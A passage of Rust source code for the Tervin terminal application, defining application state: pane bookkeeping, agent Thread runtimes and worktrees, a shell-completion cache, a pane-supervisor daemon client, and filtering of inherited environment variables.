//! Application state and the wiring between subsystems.
//!
//! Everything long-lived hangs off [`AppState`]. Subsystems do not know about
//! each other: the terminal does not know what a Thread is, and the agent runtime
//! does not know what a pane is. This module is the only place they meet, which
//! is what keeps the dependency graph a tree rather than a web.

use crate::commands::{DELIVERED, UNDELIVERED, UNDELIVERED_APPROVAL};
use crate::recorder::{audit_row, Recorder};
use agent_runtime::runtime::{
    AgentSession, ArbiterDecision, ArbiterRequest, Delivery, FormAsker, FormField, FormReply,
    FormRequest, PermissionArbiter, Unconfirmed,
};
use agent_runtime::{AgentProfile, ProfileConfig, RuntimeRegistry};
use block_engine::run::Gate;
use block_engine::{
    AuditRecord, BlockBuilder, CompiledTriggers, ProjectRead, Store, StoreError, Trigger,
    TriggerProblem, TriggerSource,
};
use file_index::FileIndex;
use git_service::GitService;
use parking_lot::{Mutex, MutexGuard, RwLock};
use rules_engine::{ActionContext, ActionKind, Decision, RulesEngine, Subject};
use serde::Serialize;
use session_manager::TerminalProfileConfig;
use shell_integration::completion::{self, CompletionError, ShellCompletions, UndrivableShell};
use shell_integration::HelpParsing;
use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};
use terminal_core::daemon::{ClientError, DaemonClient, Disconnect, PaneStatus, Replay};
use terminal_core::{PtyConfig, PtyError, PtyEvent, TerminalRegistry};
use tervin_core::{PaneId, RequestId, ThreadId};

/// How long a spill file nobody names must have gone unchanged before it is removed: well
/// past the moment between a command's end and the row that names its file (#312).
const SPILL_SWEEP_AGE: Duration = Duration::from_secs(10 * 60);

/// Per-pane bookkeeping the terminal layer does not own.
pub struct PaneState {
    pub builder: BlockBuilder,
    /// Set when this pane hosts an agent rather than a user shell.
    pub thread_id: Option<ThreadId>,
    /// The last title the program announced (OSC 0/2), if it announced one.
    ///
    /// This field was here once before, written at spawn from a value no caller ever
    /// set and read by nothing, and it was removed for exactly that. It is back
    /// because it now has a reader that is not the tab strip: `list-panes` on the
    /// control socket answers from the host, and the host is otherwise the one place
    /// the title never reaches. Written only from the builder's own de-duplicated
    /// `TitleChanged` — the same event the UI draws — so the two views cannot say
    /// different things. `None` means no program has announced one, which is an
    /// answer, not a blank to fill with the launch command.
    pub title: Option<String>,
    /// True once this process watched the pane's child exit.
    ///
    /// The pane record outlives the exit on purpose — the scrollback and the open
    /// Block are still being read — so "is it in the registry" stopped being the
    /// answer to "is it running" the day reattach landed. An observation, never an
    /// inference: set only from `PtyEvent::Exited`, which is the supervisor reporting
    /// a wait() it performed. A pane whose supervisor went away keeps `false` and
    /// sets `supervisor_lost` instead, because no exit was observed there.
    pub exited: bool,
    /// Why this window can no longer reach the supervisor holding this pane.
    ///
    /// Deliberately not an exit, and deliberately kept rather than answered by removing
    /// the pane: the child may still be running under a daemon this process cannot
    /// reach, so what is true is that this window has lost sight of it. The pane's own
    /// surface says exactly that and offers to look again — see `commands::pty_attach`.
    ///
    /// Set by the disconnect watcher `crate::run` installs, cleared when a pane is
    /// spawned or attached under the same id, which is the only way one comes back.
    pub supervisor_lost: Option<String>,
    /// The label of the window whose webview opened or took back this pane: `main`, or
    /// `quick` for the quick terminal's one pane. Reported by `list-panes` so a script can
    /// tell the quick pane from the workspace's, since the registry holds both.
    pub window: String,
}

/// A live agent Thread.
pub struct ThreadRuntime {
    /// `Arc` rather than `Box` so a caller can take a handle and release the
    /// registry lock before awaiting. Holding a lock across `.await` risks a
    /// deadlock and makes the resulting future `!Send`.
    pub session: Arc<dyn AgentSession>,
    pub profile_id: String,
    pub runtime_id: String,
    /// The agent this Thread was launched as. Held because the adapter registry can be
    /// replaced under the same runtime id while this session runs, and the saved Thread row
    /// may not exist when saving it failed at launch; a record of what is running here
    /// answers from neither.
    pub identity: tervin_core::AgentIdentity,
    /// Where this Thread's edits land: its worktree when it was given one, and the
    /// directory it was started in, with the reason, when it shares. A window that reloaded
    /// is told it again from here (#427).
    ///
    /// Held because it is the only record of where a *sharing* Thread works.
    /// [`AppState::worktrees`] answers the question for a Thread with a checkout of its
    /// own and says nothing at all about one without, so attribution built on that
    /// registry alone could name the isolated Threads and had to guess about the rest.
    /// A guess about who edited somebody's file is the guess this codebase least wants
    /// to make. See [`AppState::thread_locations`].
    pub placement: crate::commands::ThreadPlacement,
    /// Its Task held against every other Tervin while this Thread is registered (#786).
    /// `None` for a Thread no Task launched.
    pub task_hold: Option<crate::work::TaskHold>,
}

/// A git worktree Tervin cut for one Thread, so two agents editing one repository
/// cannot land in each other's working tree.
///
/// Every path here is git's own answer rather than the one Tervin asked for. On
/// macOS a request under `/var/…` comes back as `/private/var/…`, and this record is
/// what the confinement check compares against — a boundary written from the
/// request would not match the directory the agent is actually in.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct ThreadWorktree {
    /// The root of the checkout, and the whole of what
    /// [`crate::commands`] widens the project confinement to.
    pub path: PathBuf,
    /// Where inside it the Thread runs. The same position in the tree the caller
    /// asked for, so a project opened at `repo/crates` gets `<worktree>/crates`
    /// rather than being moved to the top of a repository it did not ask about.
    pub cwd: PathBuf,
    /// The repository it was cut from. `git worktree remove` has to run there, not
    /// in the worktree it is removing.
    pub repo: PathBuf,
    /// The branch `git worktree add -b` created, under `tervin/`.
    pub branch: String,
}

/// The terminal's reported light/dark state, and who wants to hear about changes.
pub struct ColorSchemeState {
    pub scheme: terminal_core::ColorScheme,
    /// Panes that enabled mode 2031. A report sent to a pane that never asked would
    /// appear as stray characters on its command line.
    pub subscribers: std::collections::HashSet<PaneId>,
    /// The panes of each window drawn with a palette of their own, whose background can be the
    /// other way round (#1025). Whole per window, as `pane_places` is.
    pub own: HashMap<String, HashMap<PaneId, terminal_core::ColorScheme>>,
}

impl ColorSchemeState {
    /// What a program in `pane` is told.
    pub fn of(&self, pane: &PaneId) -> terminal_core::ColorScheme {
        let own = self.own.values().find_map(|panes| panes.get(pane));
        own.copied().unwrap_or(self.scheme)
    }
}

impl Default for ColorSchemeState {
    fn default() -> Self {
        Self {
            // Dark until the UI says otherwise: every Tervin theme shipped dark by
            // default, and guessing light would misreport for one frame at startup.
            scheme: terminal_core::ColorScheme::Dark,
            subscribers: std::collections::HashSet::new(),
            own: HashMap::new(),
        }
    }
}

/// Answers from the user's own shell, kept long enough to be typed against.
///
/// Asking costs a whole shell. Under zsh it is a pty, an interactive shell and a
/// `compinit`: 180–510 ms a query on the machine spec 03 was measured on, the slow end
/// being `git checkout `, which shells out to git. bash and fish are subprocesses
/// rather than ptys and cost about 100 ms, which is cheaper and still nowhere near a
/// frame. The completion menu asks on a keystroke, so uncached this feature starts a
/// shell per character typed — which is why the cache is a slice of the spec rather
/// than an optimisation to be fitted afterwards.
///
/// Two things it does not do, said here rather than left to be discovered:
///
/// - **Two identical questions asked at once are both put to a shell.** The lock is
///   released for the half-second the shell takes, because holding it would put every
///   other pane's completion behind this one, and the second answer overwrites the
///   first. Single-flighting needs a caller that can actually produce the overlap;
///   03.5 is where that is known.
/// - **Failures are not remembered, and neither is a shell with no driver.** A timeout
///   is not an answer, and filing one would turn a single slow reply into ten seconds of
///   confident silence. The no-driver case is not filed either, for the opposite reason:
///   nothing was asked, and resolving that costs a few `stat` calls rather than a shell.
///   It is worth *saying* once, which is [`AppState::shell_completions`]'s job and not
///   this type's — a cache knows what the shell answered, not what the user has been
///   told.
#[derive(Default)]
pub struct CompletionCache {
    entries: RwLock<HashMap<CompletionKey, CompletionEntry>>,
    /// Shells actually started, counted so the claim this type exists to make can be
    /// asserted rather than assumed. See [`CompletionCache::spawns`].
    spawns: AtomicUsize,
}

/// One completion request answered — and, when nothing could be asked, what could not.
///
/// Two fields rather than the answer alone because the shell there is no driver for is
/// wanted *by name* and not only by reason: `AppState::notice` writes one sentence
/// naming it, and Settings puts it in a column of its own. Deriving either from the
/// answer's `reason` would mean parsing a sentence written for a human.
///
/// It travels out of the cache rather than being resolved again above it. The resolution
/// is what decided both halves — which shell was asked, and whether one could be — so a
/// caller that resolved a second time to name the shell would be a second chance to
/// disagree with the answer it is describing. `completion.rs` splits resolving from
/// asking for exactly this: whoever states the degradation needs the [`UndrivableShell`]
/// itself.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CompletionAnswer {
    /// The candidates, and how much of an answer they are.
    pub completions: ShellCompletions,
    /// The shell there is no driver for, when that is why there are no candidates.
    ///
    /// `None` whenever a shell was actually driven, including when it was driven and
    /// offered nothing — that is an answer about the user's completion system, and this
    /// field is only ever a fact about Tervin.
    pub undrivable: Option<UndrivableShell>,
}

/// What decides the answer, and therefore what an answer is filed under.
///
/// The prefix alone is not enough, and the mistake it invites is concrete: `git
/// checkout ` completes to the branches of the repository it was asked from, so a
/// prefix-keyed cache offers one project's branches inside another. The shell is here
/// for the same reason one step out — the same prefix in the same directory means
/// something different under a different zsh.
///
/// `PATH` is deliberately *not* part of the key. It is recorded on the entry instead,
/// so a change discards the answer it invalidated rather than filing a second answer
/// beside it and leaving the first to be served to nobody until it ages out.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
struct CompletionKey {
    line: String,
    cwd: PathBuf,
    /// The shell binary that was asked, from `completion_shell`.
    shell: String,
}

/// One answer, and the world it was true in.
struct CompletionEntry {
    /// The candidates *and* how much of an answer they are. Both are cached, because
    /// a `Partial` that lost its note on the way into the map would come back out as
    /// an ordinary empty answer — the shell reported as having nothing to complete
    /// rather than as having no completions installed.
    answer: ShellCompletions,
    /// `PATH` as the shell that answered had it.
    ///
    /// Kept whole rather than hashed. It is a few hundred bytes against a candidate
    /// list of several thousand, and an exact comparison has no collision to reason
    /// about — which matters for something whose only job is to notice a change.
    search_path: String,
    /// Whether `--help` parsing was allowed when this was taken.
    ///
    /// On the entry for the same reason `PATH` is: it is a condition the answer was
    /// true under rather than a second question. Turning the setting off has to
    /// *discard* every answer a program's own help contributed to, not file a second
    /// set beside them — otherwise a user who has just decided Tervin should stop
    /// running their binaries keeps being shown what running them produced.
    help: HelpParsing,
    /// When the shell answered. Measured against [`TTL`].
    at: Instant,
}

/// How long an answer stays true.
///
/// Two clocks pull against each other here. Below it: a menu opened, arrowed through,
/// closed and reopened on the same prefix is seconds of interaction, and none of it
/// should cost half a second. Above it: a branch made in the pane beside the menu has
/// to appear without restarting Tervin, and `git checkout ` is precisely the query
/// that goes stale that way. Ten seconds covers the interaction, and noticing a
/// missing branch and asking again already takes longer than that.
const TTL: Duration = Duration::from_secs(10);

/// How many answers are kept.
///
/// Every distinct prefix is a key, so this is a map keyed on user input: it grows
/// with typing and nothing else bounds it. 128 is more distinct prefixes than a long
/// session produces and still small — the largest answer measured here is `git ` at
/// 141 candidates with descriptions, about 8 KB, so a full cache of the worst case is
/// on the order of a megabyte.
const MAX_ENTRIES: usize = 128;

impl CompletionCache {
    /// An empty cache. Nothing is asked until something asks.
    pub fn new() -> Self {
        Self::default()
    }

    /// How many times a shell was actually started.
    ///
    /// Public because "the second identical prefix did not start a second shell" is
    /// the entire claim of this type, and a claim written in a comment is not one that
    /// can fail.
    pub fn spawns(&self) -> usize {
        self.spawns.load(Ordering::Relaxed)
    }

    /// Complete `line` as typed in `cwd`, under the search path Tervin is running on.
    ///
    /// `help` is the user's own answer to whether Tervin may run a program to read its
    /// flags, and it travels with the request rather than being read from the database
    /// down here: this type files answers under the conditions they were true in, and a
    /// condition it fetched for itself is one it cannot be asked about.
    pub fn complete(
        &self,
        line: &str,
        cwd: &Path,
        help: HelpParsing,
        timeout: Duration,
    ) -> Result<CompletionAnswer, CompletionError> {
        self.complete_on_path(line, cwd, &current_search_path(), help, timeout)
    }

    /// The same, told which `PATH` counts as current.
    ///
    /// A `PATH` change is what installs a new completion spec, so it invalidates every
    /// answer taken under the old one. It is a parameter rather than something read in
    /// here because it is an *input*: a cache that reads a process global at a moment
    /// of its own choosing cannot be asked whether it noticed a change, and mutating
    /// the process environment to find out is not a test — it is a data race against
    /// every other thread spawning a child.
    pub fn complete_on_path(
        &self,
        line: &str,
        cwd: &Path,
        search_path: &str,
        help: HelpParsing,
        timeout: Duration,
    ) -> Result<CompletionAnswer, CompletionError> {
        self.complete_as_shell(
            &std::env::var("SHELL").unwrap_or_default(),
            line,
            cwd,
            search_path,
            help,
            timeout,
        )
    }

    /// The same, told which shell the user runs as well as which `PATH`.
    ///
    /// `$SHELL` is an input for exactly the reason `PATH` is one, and it is a seam for
    /// exactly the reason `completion_shell_named` is one a layer down: the only other
    /// way to reach the no-driver arm from a test is to write `SHELL` into the process
    /// environment while other threads are spawning children off it, which is a data
    /// race rather than a test. Without the seam the arm below is asserted nowhere, and
    /// it is the arm that shipped wrong.
    pub fn complete_as_shell(
        &self,
        shell_program: &str,
        line: &str,
        cwd: &Path,
        search_path: &str,
        help: HelpParsing,
        timeout: Duration,
    ) -> Result<CompletionAnswer, CompletionError> {
        // Resolved before anything starts, so "there is no shell to drive" costs a
        // few `stat` calls rather than a pty and a timeout.
        match completion::completion_shell_named(shell_program, search_path) {
            Ok(shell) => self
                .complete_with(&shell, line, cwd, search_path, help, timeout)
                .map(|completions| CompletionAnswer {
                    completions,
                    undrivable: None,
                }),
            // Nothing was asked, so there is nothing to file — and nothing was asked is
            // precisely the condition the `--help` fallback exists for, so it is
            // consulted here rather than skipped. It used to be skipped: this arm
            // returned the reason directly, and the one place that ran the fallback for
            // a shell with no driver was a function nothing in the product called, so
            // the setting did nothing for the users it was written for.
            //
            // **`Ok`, and it has to stay `Ok`.** The temptation is to return
            // `Err(CompletionError::Unsupported)` here, because the code it maps to is
            // spelled `completion_unsupported` and this is the unsupported shell. It is
            // not that error — `CompletionError::Unsupported`'s own doc says so, and it
            // means a driver whose binary vanished between resolving and running — and
            // an `Err` would leave the line above unreached, taking the fallback away
            // from the users it was just given back to. The shortfall travels in
            // `support`, which every other shortfall already travels in.
            Err(undrivable) => Ok(CompletionAnswer {
                // `_within`, so the caller's budget reaches the help run. The
                // drivable branch above has passed its deadline down since
                // `completions_from_within`; this one kept the interactive second and
                // charged a test's claim about a code path to a runner's scheduler.
                completions: completion::no_driver_completions_within(
                    &undrivable,
                    line,
                    cwd,
                    search_path,
                    help,
                    timeout,
                ),
                // Handed back rather than dropped: this is the only place the shell that
                // could not be driven is known by name, and 03.6's notice names it.
                undrivable: Some(undrivable),
            }),
        }
    }

    /// The same again, told which shell to ask rather than resolving one.
    ///
    /// Private, and the resolution above is why: a second resolve here would be a
    /// second chance to disagree about which shell an answer came from, inside the type
    /// whose whole job is to file answers under the shell that gave them.
    fn complete_with(
        &self,
        shell: &completion::CompletionShell,
        line: &str,
        cwd: &Path,
        search_path: &str,
        help: HelpParsing,
        timeout: Duration,
    ) -> Result<ShellCompletions, CompletionError> {
        let key = CompletionKey {
            line: line.to_string(),
            cwd: cwd.to_path_buf(),
            shell: shell.program().display().to_string(),
        };

        if let Some(cached) = self.lookup(&key, search_path, help) {
            return Ok(cached);
        }

        // Counted before the attempt, not after it: a shell that started and timed out
        // cost what a shell costs, and a counter that only saw the successes would
        // report a cache doing better than it is.
        self.spawns.fetch_add(1, Ordering::Relaxed);
        let answer = completion::completions_from(shell, line, cwd, search_path, help, timeout)?;
        self.remember(key, &answer, search_path, help);
        Ok(answer)
    }

    /// The answer on file, when it is still the answer the shell would give.
    fn lookup(
        &self,
        key: &CompletionKey,
        search_path: &str,
        help: HelpParsing,
    ) -> Option<ShellCompletions> {
        {
            let entries = self.entries.read();
            match entries.get(key) {
                None => return None,
                Some(entry) if entry.still_true(search_path, help) => {
                    return Some(entry.answer.clone())
                }
                Some(_) => {}
            }
        }
        // Stale, so it goes now rather than aging out. Leaving it would mean a `PATH`
        // that changed back inside the TTL is served an answer the intervening change
        // already invalidated.
        self.entries.write().remove(key);
        None
    }

    fn remember(
        &self,
        key: CompletionKey,
        answer: &ShellCompletions,
        search_path: &str,
        help: HelpParsing,
    ) {
        let mut entries = self.entries.write();
        if entries.len() >= MAX_ENTRIES && !entries.contains_key(&key) {
            make_room(&mut entries);
        }
        entries.insert(
            key,
            CompletionEntry {
                answer: answer.clone(),
                search_path: search_path.to_string(),
                help,
                at: Instant::now(),
            },
        );
    }
}

impl CompletionEntry {
    /// Whether this is still what the shell would answer.
    fn still_true(&self, search_path: &str, help: HelpParsing) -> bool {
        self.search_path == search_path && self.help == help && self.at.elapsed() < TTL
    }
}

/// Make room for one more answer.
///
/// Expired entries first, because they are dead weight rather than a choice; the
/// oldest survivor only if nothing had expired. Oldest by when the shell answered
/// rather than by when the answer was last read — the two disagree only for an entry
/// being read repeatedly, and such an entry is also the one closest to expiring, so
/// tracking reads would buy a field and a write on every hit for a difference
/// measured in seconds.
fn make_room(entries: &mut HashMap<CompletionKey, CompletionEntry>) {
    entries.retain(|_, entry| entry.at.elapsed() < TTL);
    if entries.len() < MAX_ENTRIES {
        return;
    }
    let oldest = entries
        .iter()
        .min_by_key(|(_, entry)| entry.at)
        .map(|(key, _)| key.clone());
    if let Some(oldest) = oldest {
        entries.remove(&oldest);
    }
}

/// `PATH` as this process has it.
///
/// Lossy on the vanishingly rare non-UTF-8 entry, which is the right trade here: the
/// value is handed to a shell as an environment variable and compared against itself,
/// and refusing to complete because one directory on the path is not UTF-8 would be a
/// worse answer than completing under a path with one mangled entry.
fn current_search_path() -> String {
    std::env::var_os("PATH")
        .unwrap_or_default()
        .to_string_lossy()
        .into_owned()
}

// ============================================================ the pane supervisor

/// The socket the app looks for a daemon on.
///
/// The one `tervin daemon` serves on too, and `tests/supervisor_choice.rs` holds the two
/// equal.
///
/// Short on purpose. `socket_dir` budgets twenty bytes for a socket's name because the
/// hook socket needs nineteen, and a Unix socket path is capped near a hundred and four
/// bytes in total.
pub fn daemon_socket() -> PathBuf {
    tervin_core::paths::socket_dir().join("daemon.sock")
}

/// What [`AppState::new`] says about the supervisor it did not go looking for.
///
/// `new` deliberately does not connect to anything. A daemon is by definition a process
/// that outlives its caller, and `cargo test` builds application state in several places
/// — `tests/system_color_scheme.rs` and `tests/triggers_store.rs` among them — each of
/// which would otherwise leave one behind per test binary. Which supervisor is in force
/// is the caller's decision, and [`crate::run`] is the caller that makes it.
const NO_DAEMON_ASKED_FOR: &str = "No daemon was asked for; panes end when this window does.";

/// Which process owns this session's pseudo-terminals.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum SupervisorKind {
    /// A separate process, reached over a Unix socket.
    Daemon,
    /// This one. Panes end when it does.
    Window,
}

/// Which supervisor is in force, for the surface that has to say so.
///
/// An observation in both directions: `Daemon` is only ever reported for a daemon that
/// answered a handshake, and `Window` always carries the reason it is the answer. A bare
/// "in-process" would leave a user unable to tell a Tervin that never looked for a daemon
/// from one that found a daemon it could not speak to.
#[derive(Debug, Clone, Serialize)]
pub struct SupervisorStatus {
    pub kind: SupervisorKind,
    /// Where the daemon was reached. `Some` exactly when `kind` is `Daemon`.
    pub socket: Option<String>,
    /// Why panes are owned by this window. `Some` exactly when `kind` is `Window`.
    pub reason: Option<String>,
    /// Why the connection to that daemon is no longer usable, once it is not.
    ///
    /// The kind stays `Daemon`, because a daemon is still who owns the panes — what
    /// changed is that this window cannot reach it. Reporting `Window` instead would
    /// claim the panes end with this window, which is the opposite of what happened:
    /// they are somewhere this process can no longer see. A row that went on showing
    /// only the socket would be claiming a working connection, which is the whole of
    /// what this field exists to stop.
    pub lost: Option<String>,
}

/// Who owns the pseudo-terminals, and the four calls the app makes on them.
///
/// [`TerminalRegistry`] and [`DaemonClient`] take the same four arguments in the same
/// order by design, so this is dispatch and almost nothing else. What it is not is
/// discovery: neither arm is chosen by sniffing at startup from in here. `AppState::new`
/// takes the in-process arm outright and [`Terminals::connect`] is a decision a caller
/// makes on purpose, which is what keeps a test suite from spawning daemons.
pub enum Terminals {
    /// A daemon that answered. Panes it opens outlive this process.
    Daemon(DaemonSupervisor),
    /// This process. Panes end with it, and `reason` says why it is the one.
    InProcess {
        registry: TerminalRegistry,
        reason: String,
        /// What to say at startup, when falling back here is worth interrupting for.
        ///
        /// `None` for the ordinary launch — nothing was listening, which is the state
        /// every terminal before tmux is in permanently and which Settings states
        /// without interrupting anyone. `Some` when a daemon *answered* and could not
        /// be used: the user has a supervisor holding processes and Tervin is not
        /// using it, which they can act on and would otherwise only find by opening
        /// Settings.
        notice: Option<String>,
        /// Where a supervisor was looked for, or `None` where none was: a test's state must
        /// never reach the one a person is using.
        socket: Option<PathBuf>,
    },
}

/// Whether the daemon answers now, for Diagnostics: `daemon_status`'s reply.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum DaemonStatus {
    /// This window owns its pseudo-terminals, and why.
    NoDaemon { reason: String },
    /// The daemon this window connected to at launch, asked again.
    Daemon {
        socket: String,
        /// True only when a pane list came back within the patience.
        reachable: bool,
        /// Every pane the daemon owns, not only this window's.
        panes: Vec<DaemonPane>,
        error: Option<String>,
    },
}

/// One pane in the daemon's list: no child, which Diagnostics does not draw.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct DaemonPane {
    pub pane_id: String,
    pub alive: bool,
}

/// How long the whole round trip may take, connect and handshake included.
pub const DAEMON_PROBE_PATIENCE: Duration = Duration::from_secs(2);

/// Ask the daemon on `socket` for its panes, on a connection of its own.
///
/// Its own connection because a list that outlasts the client's patience ends the
/// connection it was asked on, and the window's panes are on the shared one. Sends a hello
/// and a list and nothing else: it starts, stops, attaches to and closes nothing.
pub fn probe_daemon(socket: &Path, patience: Duration) -> DaemonStatus {
    // One question at a time: a probe past its patience is still waiting on its thread,
    // and a second beside it would only stack another connection on a daemon not answering.
    static ASKING: Mutex<Vec<PathBuf>> = Mutex::new(Vec::new());
    let (tx, rx) = std::sync::mpsc::channel();
    let path = socket.to_path_buf();
    let asked = if ASKING.lock().contains(&path) {
        Ok(None)
    } else {
        ASKING.lock().push(path.clone());
        let done = path.clone();
        std::thread::Builder::new()
            .name("tervin-daemon-probe".to_string())
            .spawn(move || {
                let _ = tx.send(DaemonClient::connect(&path).and_then(|client| client.list()));
                ASKING.lock().retain(|asking| asking != &path);
            })
            .map(Some)
            .inspect_err(|_| ASKING.lock().retain(|asking| asking != &done))
    };
    let answer = match asked {
        Ok(None) => Err("The daemon has not answered the last question yet.".to_string()),
        Err(e) => Err(e.to_string()),
        Ok(_) => match rx.recv_timeout(patience) {
            Ok(answer) => answer.map_err(|e| e.to_string()),
            Err(_) => Err(format!(
                "The daemon did not answer within {} seconds.",
                patience.as_secs()
            )),
        },
    };
    let socket = socket.display().to_string();
    match answer {
        Ok(panes) => DaemonStatus::Daemon {
            socket,
            reachable: true,
            panes: panes
                .into_iter()
                .map(|pane| DaemonPane {
                    pane_id: pane.pane_id.as_str().to_string(),
                    alive: pane.alive,
                })
                .collect(),
            error: None,
        },
        Err(error) => DaemonStatus::Daemon {
            socket,
            reachable: false,
            panes: Vec::new(),
            error: Some(error),
        },
    }
}

/// A daemon, the connection to it, and who to tell when that connection goes.
///
/// The connection is behind a lock because it is replaceable. A supervisor that went
/// away leaves this window holding a client that can only refuse, and a window that
/// could never open another pane until it was relaunched would turn one failure into
/// two. So [`DaemonSupervisor::reconnected`] looks for a daemon again — but only on
/// the two calls that establish a pane, never on the keystroke path, where a `connect`
/// per character would be a syscall in the way of typing.
pub struct DaemonSupervisor {
    socket: PathBuf,
    client: RwLock<Arc<DaemonClient>>,
    /// Re-registered on every connection, because a watcher is a promise about
    /// reaching a daemon rather than about one socket. Held so a reconnect does not
    /// silently stop reporting the next disconnection.
    watcher: RwLock<Option<DisconnectWatcher>>,
    /// The program to start a supervisor with when a new pane finds the last one gone, or
    /// `None` where Tervin may not start one (#992).
    restart: Option<PathBuf>,
    /// Whether a new pane is kept. False where the person switched that off and a supervisor
    /// still holds panes from before: those are shown again, and new ones end with the window.
    keeps_new: bool,
    /// Held while a lost connection is replaced: two panes opening at once would otherwise
    /// each make one, and the pane on the one that lost would never be heard from again.
    reconnecting: Mutex<()>,
    /// The panes this window holds itself: the quick terminal's, which nothing would pick up
    /// again, and any opened while new ones are not kept or no supervisor could be started.
    here: TerminalRegistry,
}

/// Told, once per connection, that this window can no longer reach the daemon.
///
/// `Arc` rather than the `Box` `DaemonClient::on_disconnect` takes, because this side
/// keeps it: the same watcher is registered again on every reconnection, and a `FnOnce`
/// could only be handed over once.
pub type DisconnectWatcher = Arc<dyn Fn(Disconnect) + Send + Sync>;

impl DaemonSupervisor {
    /// The connection as it stands, whether or not it still works.
    fn current(&self) -> Arc<DaemonClient> {
        Arc::clone(&self.client.read())
    }

    /// A usable connection to the daemon, connecting again if the one held has ended.
    ///
    /// The check is `connection_ended`, which is an observation: the reader thread saw
    /// the socket close, or a write failed. Nothing here probes a connection that has
    /// not said anything is wrong — a round trip before every spawn would put the
    /// socket's latency in front of opening a pane, and would still be out of date by
    /// the time the spawn went out.
    fn reconnected(&self) -> Result<Arc<DaemonClient>, ClientError> {
        let held = self.current();
        if held.connection_ended().is_none() {
            return Ok(held);
        }
        let one_at_a_time = self.reconnecting.lock();
        let held = self.current();
        if held.connection_ended().is_none() {
            return Ok(held);
        }
        let fresh = DaemonClient::connect(&self.socket)?;
        // Swapped under the write lock, and the old client is dropped with it: its
        // socket is already shut and its sinks belong to panes this window has been
        // told it lost.
        *self.client.write() = Arc::clone(&fresh);
        // Before the watcher, which may call back in here.
        drop(one_at_a_time);
        self.watch_with(&fresh);
        Ok(fresh)
    }

    /// A connection to a daemon started again, where `gone` says none is listening.
    ///
    /// For a new pane and not for an attach: a daemon started now has never heard of the pane
    /// an attach asks for.
    fn restarted(&self, gone: ClientError, exe: &Path) -> Result<Arc<DaemonClient>, String> {
        if !matches!(gone, ClientError::Connect { .. }) {
            return Err(gone.to_string());
        }
        crate::kept::start(exe, &self.socket, crate::kept::DEFAULT_IDLE_TIMEOUT)?;
        self.reconnected().map_err(|e| e.to_string())
    }

    /// Be told whenever a connection to this daemon ends, including later ones.
    pub fn watch(&self, notify: DisconnectWatcher) {
        *self.watcher.write() = Some(Arc::clone(&notify));
        self.watch_with(&self.current());
    }

    fn watch_with(&self, client: &DaemonClient) {
        // Cloned out and the guard dropped before the registration, because
        // `on_disconnect` runs the watcher on the spot for a connection that has already
        // ended — and the watcher is the app's own code, free to call back in here for
        // another connection. Held across that call, this read would be a lock a
        // reconnect on the same thread waits for.
        let notify = self.watcher.read().clone();
        let Some(notify) = notify else {
            return;
        };
        client.on_disconnect(Box::new(move |lost| notify(lost)));
    }
}

/// What a supervisor could not do, whichever one is in force.
///
/// Both halves are kept as they were written. A pane that did not open is explained by
/// the thing that refused to open it, and flattening `could not connect to a daemon at
/// /…/daemon.sock` and `session … is not running` into one wording would lose which of
/// the two happened.
#[derive(Debug, thiserror::Error)]
pub enum TerminalError {
    #[error(transparent)]
    InProcess(#[from] PtyError),
    #[error(transparent)]
    Daemon(#[from] ClientError),
    /// There was never anything to take over, and this is why.
    ///
    /// Its own variant rather than a `PtyError`, because it is not a failure of the
    /// supervisor in force — it is that supervisor answering correctly. A window that
    /// owns its own pseudo-terminals has none left from a previous window, and saying
    /// so is the difference between "your pane could not be reattached" and "there was
    /// no pane here to reattach to".
    #[error("{0}")]
    NothingToAttachTo(String),
}

/// Variables the PTY layer sets from the pane's own configuration.
///
/// `PtySession::spawn` writes each of these and writes them *before* it applies the extra
/// pairs a config carries, so anything sent under these names lands on top of the pane's
/// own. A `TERM` copied out of whatever launched Tervin would tell the child it is a
/// `screen` or a `dumb` terminal when it is neither.
const PANE_IDENTITY: [&str; 5] = [
    "TERM",
    "COLORTERM",
    "TERM_PROGRAM",
    "TERM_PROGRAM_VERSION",
    "TERVIN_PANE",
];

/// Variables a pane must not inherit, whoever spawns it.
///
/// The list `terminal-core`'s `PtySession::spawn` strips, for the reason given there:
/// these mark a process as living inside an agent session, Tervin inherits them whenever
/// it is launched from one, and a shell that inherits them is not the shell the user
/// thinks they opened. It is repeated here rather than shared because the strip there is
/// applied to the *spawning* process's environment — the daemon's — and an extra pair
/// applied afterwards would put back exactly what it removed. If that list grows, this
/// one has to grow with it; `tests/supervisor_choice.rs` holds the claim for the names
/// that are on it today.
const NOT_INHERITED: [&str; 7] = [
    "CLAUDECODE",
    "CLAUDE_CODE_SESSION_ID",
    "CLAUDE_CODE_CHILD_SESSION",
    "CLAUDE_CODE_ENTRYPOINT",
    "CLAUDE_PID",
    "CLAUDE_PARENT_SESSION_ID",
    "INIT_CWD",
];

/// The same thing for the package manager that started Tervin, which is open-ended.
const NOT_INHERITED_PREFIXES: [&str; 2] = ["npm_", "PNPM_"];

/// This process's environment, as a pane opened in another process should receive it.
///
/// Nothing here is sent anywhere the pane's own environment was not already going: this
/// is the set of variables the child would have inherited had the PTY been opened in
/// this process, travelling over a socket in Tervin's own `0700` directory to reach the
/// process that now opens it instead.
pub(crate) fn app_environment() -> Vec<(String, String)> {
    std::env::vars_os()
        // A name or value that is not UTF-8 is left out rather than mangled. It crosses
        // as JSON, and a lossy conversion would hand the child a value this process does
        // not hold — which is worse than the child seeing whatever the other process has
        // under that name, the same thing every variable not listed here gets.
        .filter_map(|(key, value)| Some((key.into_string().ok()?, value.into_string().ok()?)))
        .filter(|(key, _)| {
            !PANE_IDENTITY.contains(&key.as_str())
                && !NOT_INHERITED.contains(&key.as_str())
                && !NOT_INHERITED_PREFIXES
                    .iter()
                    .any(|prefix| key.starts_with(prefix))
        })
        .collect()
}

/// Every live pane's child in a registry of this process's own.
fn children_of(registry: &TerminalRegistry) -> Vec<crate::peer::PaneChild> {
    registry
        .pane_ids()
        .into_iter()
        .filter_map(|id| registry.get(&id).map(|session| (id, session)))
        .filter(|(_, session)| session.is_alive())
